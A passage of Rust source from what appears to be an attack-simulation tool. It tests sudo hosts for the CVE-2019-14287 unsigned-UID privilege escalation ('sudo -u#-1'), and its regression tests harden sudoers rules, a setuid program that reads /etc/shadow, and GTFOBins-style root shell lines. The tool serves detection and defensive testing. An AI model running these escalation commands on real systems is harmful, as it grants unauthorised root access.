                    writeln!(log_file_handle, "ERROR executing sudo -u#-1: {e}").unwrap();
                    test_results.push("ERROR with -u#-1".to_string());
                }
            }

            // Test variant 2: -u#4294967295 (large unsigned integer)
            if test_both {
                writeln!(
                    log_file_handle,
                    "\n## Testing sudo -u#4294967295 vulnerability"
                )
                .unwrap();
                info!("Testing sudo -u#4294967295 {command}");

                let exploit_cmd_2 = format!("sudo -n -u#4294967295 {command}");
                let result_2 = Command::new("bash")
                    .arg("-c")
                    .arg(&exploit_cmd_2)
                    .output()
                    .await;

                match result_2 {
                    Ok(output) => {
                        let exit_code = output.status.code().unwrap_or(-1);
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let stderr = String::from_utf8_lossy(&output.stderr);

                        writeln!(log_file_handle, "Command: {exploit_cmd_2}").unwrap();
                        writeln!(log_file_handle, "Exit code: {exit_code}").unwrap();
                        writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                        writeln!(log_file_handle, "STDERR: {stderr}").unwrap();

                        let verdict = classify_sudo_uid_response(exit_code, &stdout, &stderr);
                        if verdict == SudoUidVerdict::Vulnerable {
                            writeln!(log_file_handle, "CRITICAL: sudo -u#4294967295 vulnerability EXPLOITED! Gained root privileges").unwrap();
                            test_results.push("VULNERABLE to -u#4294967295".to_string());
                        } else if verdict == SudoUidVerdict::Protected {
                            writeln!(
                                log_file_handle,
                                "SECURE: sudo properly blocked -u#4294967295 attempt"
                            )
                            .unwrap();
                            test_results.push("PROTECTED against -u#4294967295".to_string());
                        } else {
                            writeln!(
                                log_file_handle,
                                "UNKNOWN: Unexpected response to -u#4294967295 attempt"
                            )
                            .unwrap();
                            test_results.push("UNKNOWN response to -u#4294967295".to_string());
                        }
                    }
                    Err(e) => {
                        writeln!(log_file_handle, "ERROR executing sudo -u#4294967295: {e}")
                            .unwrap();
                        test_results.push("ERROR with -u#4294967295".to_string());
                    }
                }
            }

            writeln!(log_file_handle, "\n## Test Summary").unwrap();
            for result in &test_results {
                writeln!(log_file_handle, "- {result}").unwrap();
            }

            let success = !test_results.is_empty();
            let message = if test_results.iter().any(|r| r.contains("VULNERABLE")) {
                "CRITICAL: System vulnerable to sudo unsigned integer privilege escalation (CVE-2019-14287)".to_string()
            } else if test_results.iter().any(|r| r.contains("PROTECTED")) {
                "System appears protected against sudo unsigned integer privilege escalation"
                    .to_string()
            } else {
                format!(
                    "Completed sudo unsigned integer privilege escalation test - Results: {}",
                    test_results.join(", ")
                )
            };

            info!("Sudo unsigned integer privilege escalation test completed");

            Ok(SimulationResult {
                technique_id: self.info().id,
                success,
                message,
                artifacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            remove_artifacts(artifacts)
        })
    }
}

#[cfg(test)]
mod val110_tests {
    use super::*;

    /// val110 PKC-05: the beacon could run whatever the sinkhole served, as root.
    #[test]
    fn the_cron_beacon_never_fires_and_never_pipes_to_a_shell() {
        let line = cron_beacon_line("10.99.0.20", "f88038a9");
        let fields: Vec<&str> = line.split_whitespace().collect();
        assert_eq!(&fields[..5], ["0", "0", "31", "2", "*"], "31 February never comes");
        assert!(!line.contains("| sh") && !line.contains("|sh"), "{line}");
        assert!(line.contains("-o /dev/null"), "{line}");
        assert!(line.ends_with("# signalbench-f88038a9\n"));
    }

    /// val110 PKC-04: the account had the published password 'password'
    /// (execute's own fallback is pinned by accounts'
    /// a_test_account_gets_a_random_password_unless_one_is_given).
    #[test]
    fn test_accounts_get_a_random_password() {
        let a = account_password(None);
        let b = account_password(None);
        assert_ne!(a, b);
        assert!(a.len() >= 24 && a != "password");
        let info = LocalAccountCreation {}.info();
        let p = info.parameters.iter().find(|p| p.name == "password").unwrap();
        assert!(p.default.is_none(), "no published default password");
    }

    /// S2: cleanup copied every file it found in a directory anyone could
    /// have made into /etc/sudoers.d.  It copies nothing back, whatever is in
    /// the backup directory, and the backup is a directory of the run's own.
    #[test]
    fn sudoers_cleanup_never_installs_what_is_in_the_backup_directory() {
        let from = tempfile::tempdir().unwrap();
        fs::write(from.path().join("10-admin"), "alice ALL=(ALL) ALL\n").unwrap();
        std::os::unix::fs::symlink("/etc/shadow", from.path().join("link")).unwrap();
        let base = from.path().join("signalbench_sudoers_backup");
        fs::create_dir(&base).unwrap();
        fs::write(base.join("zz"), "nobody ALL=(ALL) NOPASSWD: ALL\n").unwrap();
        let dir = private_run_dir(base.to_str().unwrap()).unwrap();
        assert!(!Path::new(&dir).join("zz").exists(), "not the planted directory");
        assert_eq!(back_up_sudoers_d(from.path(), Path::new(&dir)).unwrap(), 1);
        use std::os::unix::fs::MetadataExt;
        let saved = fs::symlink_metadata(Path::new(&dir).join("10-admin")).unwrap();
        assert_eq!(saved.mode() & 0o777, 0o600);
        // cleanup with a planted file in the backup directory: the rule and
        // the directory go, and sudoers.d gets nothing
        let etc = tempfile::tempdir().unwrap();
        fs::write(etc.path().join("10-admin"), "alice ALL=(ALL) ALL\n").unwrap();
        let rule = etc.path().join("99-signalbench-test").to_string_lossy().into_owned();
        fs::write(&rule, SUDOERS_HEADER).unwrap();
        fs::write(Path::new(&dir).join("zz"), "nobody ALL=(ALL) NOPASSWD: ALL\n").unwrap();
        sudoers_cleanup(&rule, &[format!("backup:{dir}"), rule.clone()]).unwrap();
        let left: Vec<_> = fs::read_dir(etc.path()).unwrap().flatten().map(|e| e.file_name()).collect();
        assert_eq!(left, ["10-admin"]);
        assert!(!Path::new(&dir).exists());
        // a rule that cannot be removed is an Err (a directory stands in)
        fs::create_dir_all(Path::new(&rule).join("x")).unwrap();
        fs::set_permissions(&rule, std::os::unix::fs::PermissionsExt::from_mode(0o500)).unwrap();
        let r = sudoers_cleanup(&rule, std::slice::from_ref(&rule));
        fs::set_permissions(&rule, std::os::unix::fs::PermissionsExt::from_mode(0o700)).unwrap();
        if unsafe { libc::geteuid() } != 0 {
            assert!(r.unwrap_err().contains("not removed"));
        }
    }

    /// S10: www-data had python3 as root, and the target NOPASSWD: ALL, for
    /// as long as the run lasted.  In force are only commands that do nothing.
    #[test]
    fn the_sudoers_rules_in_force_grant_nothing_worth_having() {
        let text = sudoers_rules("alice");
        assert_eq!(text.lines().next(), Some(SUDOERS_HEADER));
        let in_force: Vec<&str> = text.lines().filter(|l| !l.starts_with('#')).collect();
        assert_eq!(in_force.len(), 2, "{text}");
        for rule in &in_force {
            let commands = rule.split("NOPASSWD:").nth(1).unwrap();
            for c in commands.split(',').map(str::trim) {
                assert!(
                    matches!(c.rsplit('/').next().unwrap(), "id" | "whoami" | "true") && c.starts_with('/'),
                    "{rule}"
                );
            }
        }
        // what detection content looks for is still in the file
        assert!(text.contains("# alice ALL=(ALL) NOPASSWD: ALL\n"));
        assert!(text.contains("# www-data ALL=(root) NOPASSWD: /usr/bin/python3\n"));
        // and visudo, where there is one, takes it
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("rules");
        fs::write(&file, &text).unwrap();
        if let Ok(out) = crate::utils::subprocess::StdCommand::new("visudo").args(["-c", "-f"]).arg(&file).output() {
            assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
        }
        assert!(is_our_sudoers_file(&file));
        fs::write(&file, "alice ALL=(ALL) ALL\n").unwrap();
        assert!(!is_our_sudoers_file(&file), "an administrator's file is not ours to replace");
    }

    /// S9: the setuid-root test program printed root's password hash to
    /// anyone who ran it.
    #[test]
    fn the_suid_test_program_never_prints_what_it_read() {
        assert!(SUID_TEST_SOURCE.contains("fopen(\"/etc/shadow\""));
        for line in SUID_TEST_SOURCE.lines().filter(|l| l.contains("printf")) {
            assert!(!line.contains("buffer"), "{line}");
        }
        let dir = tempfile::tempdir().unwrap();
        let src = dir.path().join("t.c");
        fs::write(&src, SUID_TEST_SOURCE.replace("/etc/shadow", dir.path().join("secret").to_str().unwrap())).unwrap();
        fs::write(dir.path().join("secret"), "root:$y$HASH:20000::::::\n").unwrap();
        let bin = dir.path().join("t");
        let gcc = crate::utils::subprocess::StdCommand::new("gcc").arg("-o").arg(&bin).arg(&src).output();
        if !gcc.is_ok_and(|o| o.status.success()) {
            eprintln!("no gcc here: only the source is checked");
            return;
        }
        let out = crate::utils::subprocess::StdCommand::new(&bin).output().unwrap();
        let text = String::from_utf8_lossy(&out.stdout);
        assert!(out.status.success() && text.contains("Read 25 bytes"), "{text}");
        assert!(!text.contains("HASH") && !text.contains("root:"), "{text}");
        assert!(text.contains(&format!("Effective UID: {}", unsafe { libc::geteuid() })), "{text}");
    }

    /// T1068 ran any NOPASSWD command whose line contained "id" or "ls".
    #[test]
    fn only_system_programs_that_change_nothing_are_tried_through_sudo() {
        for ok in ["/usr/bin/id", "/bin/ls -la /root", "/usr/bin/cat /etc/hostname", "/bin/true"] {
            assert!(harmless_sudo_command(ok), "{ok}");
        }
        for no in [
            "/opt/app/invalidate-cache", "/usr/local/sbin/tools.sh", "/home/bob/bin/id",
            "/usr/bin/systemctl restart validator", "/bin/cat /var/log/*", "id", "",
        ] {
            assert!(!harmless_sudo_command(no), "{no}");
        }
    }

    /// v1.10 rc 2, ACC-3: what was taken from a `sudo -l` line began with
    /// its tag, "NOPASSWD: /usr/bin/id", and was never run.
    #[test]
    fn nopasswd_commands_are_read_from_what_sudo_prints() {
        let sudo_l = "Matching Defaults entries for alice on web1:\n    \
             env_reset, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\n\n\
             User alice may run the following commands on web1:\n    \
             (ALL : ALL) ALL\n    \
             (root) NOPASSWD: /usr/bin/id, /usr/bin/ls -la /root, /opt/app/run --port 80:81\n    \
             (ALL) NOPASSWD: ALL\n    \
             (www-data : www-data) SETENV: NOPASSWD: /usr/bin/whoami \"\"\n    \
             (root) /usr/bin/cat /etc/shadow, NOPASSWD: NOEXEC: /bin/true, PASSWD: /usr/bin/pwd\n";
        assert_eq!(
            nopasswd_commands(sudo_l),
            ["/usr/bin/id", "/usr/bin/ls -la /root", "/opt/app/run --port 80:81", "/usr/bin/whoami", "/bin/true"]
        );
        let run: Vec<String> =
            nopasswd_commands(sudo_l).into_iter().filter(|c| harmless_sudo_command(c)).collect();
        assert_eq!(run, ["/usr/bin/id", "/usr/bin/ls -la /root", "/usr/bin/whoami", "/bin/true"]);
    }

    /// v1.10 rc 2, ACC-1: any setuid file named env, find, perl ... below
    /// /usr/local/bin was run by root, whoever had put it there.
    #[test]
    fn a_setuid_program_another_user_can_change_is_never_run() {
        use std::os::unix::fs::PermissionsExt;
        // root's own: the published line, quoted
        assert_eq!(gtfobin_line("/usr/bin/env").unwrap().unwrap(), "timeout 1 /usr/bin/env /bin/sh -p -c id");
        assert!(gtfobin_line("/usr/bin/passwd").is_none());
        let d = tempfile::tempdir().unwrap();
        for (dir, mode) in [("open", 0o777), ("group", 0o2775), ("own", 0o755), ("x;id;", 0o777)] {
            let dir = d.path().join(dir);
            fs::create_dir(&dir).unwrap();
            fs::set_permissions(&dir, fs::Permissions::from_mode(mode)).unwrap();
            let plant = dir.join("env");
            fs::write(&plant, "#!/bin/sh\nid\n").unwrap();
            fs::set_permissions(&plant, fs::Permissions::from_mode(0o4755)).unwrap();
            let line = gtfobin_line(plant.to_str().unwrap()).unwrap();
            // as root the file of the "own" directory is root's alone
            let roots = mode == 0o755 && unsafe { libc::geteuid() } == 0;
            assert_eq!(line.is_ok(), roots, "{mode:o}: {line:?}");
        }
        // root's own program, by a path another user can lead elsewhere
        let link = d.path().join("open/link");
        std::os::unix::fs::symlink("/usr/bin", &link).unwrap();
        let line = gtfobin_line(link.join("env").to_str().unwrap()).unwrap();
        assert!(line.unwrap_err().contains("another user can change"));
    }

    /// v1.10 rc 2, ACC-4: "[OK] Sudo access granted", "[OK] SSH keys
    /// generated" and "[OK] Set setcap" stood in results without the step.
    #[test]
    fn a_step_that_failed_is_not_ok_in_the_result() {
        let done = account_message("sbtest", &Ok(()), &Ok(()), &Ok(()));
        assert!(done.starts_with("Successfully created") && !done.contains("[FAIL]"), "{done}");
        let no = |why: &str| Err::<(), String>(why.to_string());
        for (group, keys) in [(no("no group"), Ok(())), (Ok(()), no("ssh-keygen not run"))] {
            let m = account_message("sbtest", &group, &keys, &Ok(()));
            assert!(m.starts_with("[PARTIAL] ") && m.matches("[FAIL]").count() == 1, "{m}");
            assert_eq!(m.contains("[OK] Sudo access granted"), group.is_ok(), "{m}");
            assert_eq!(m.contains("[OK] SSH keys generated"), keys.is_ok(), "{m}");
        }
        assert_eq!(step_line("Set setcap", &no("setcap not run")), "[FAIL] Set setcap: setcap not run");
        // and the fixed text is gone from both results
        let source = include_str!("privilege_escalation.rs");
        let code = &source[..source.find("mod val110_tests").unwrap()];
        for claim in ["Verified SUID bit set", "Set setcap", "Sudo access granted", "SSH keys generated in"] {
            assert!(!code.contains(&format!("[OK] {claim}")), "{claim}");
        }
    }

    /// v1.10 rc 2, ACC-5: with SUDO_USER=CORP\\alice T1548.003 failed with
    /// its default parameters.
    #[test]
    fn a_sudo_user_that_is_no_plain_name_is_not_the_default_target() {
        assert_eq!(default_sudoers_target(Some("alice"), "root"), "alice");
        for other in ["CORP\\alice", "a b", "x\nroot ALL=(ALL) ALL", "", "root"] {
            assert_eq!(default_sudoers_target(Some(other), "root"), "root", "{other:?}");
        }
    }

    /// val110 PKC-20: as root `sudo -n id -u` is 0 whatever the rule says.
    #[test]
    fn sudoers_verification_runs_as_the_target_user() {
        assert_eq!(default_sudoers_target(Some("alice"), "root"), "alice");
        assert_eq!(default_sudoers_target(Some("root"), "root"), "root");
        assert_eq!(default_sudoers_target(None, "bob"), "bob");
        let (prog, args, is_root) = sudoers_verify_plan("alice");
        assert_eq!(prog, "runuser");
        assert_eq!(args, ["-u", "alice", "--", "sudo", "-n", "id", "-u"]);
        assert!(!is_root);
        let (_, _, is_root) = sudoers_verify_plan("root");
        assert!(is_root, "a root target is only a baseline");
    }

    /// val110 PKC-21: sudo 1.9.16p2 answers "sudo: unknown user #-1", rc 1.
    #[test]
    fn a_patched_sudo_is_protected() {
        assert_eq!(
            classify_sudo_uid_response(1, "", "sudo: unknown user #-1\n"),
            SudoUidVerdict::Protected
        );
        assert_eq!(
            classify_sudo_uid_response(0, "uid=0(root) gid=0(root)", ""),
            SudoUidVerdict::Vulnerable
        );
        assert_eq!(
            classify_sudo_uid_response(127, "", "bash: sudo: command not found"),
            SudoUidVerdict::Unknown
        );
    }
}
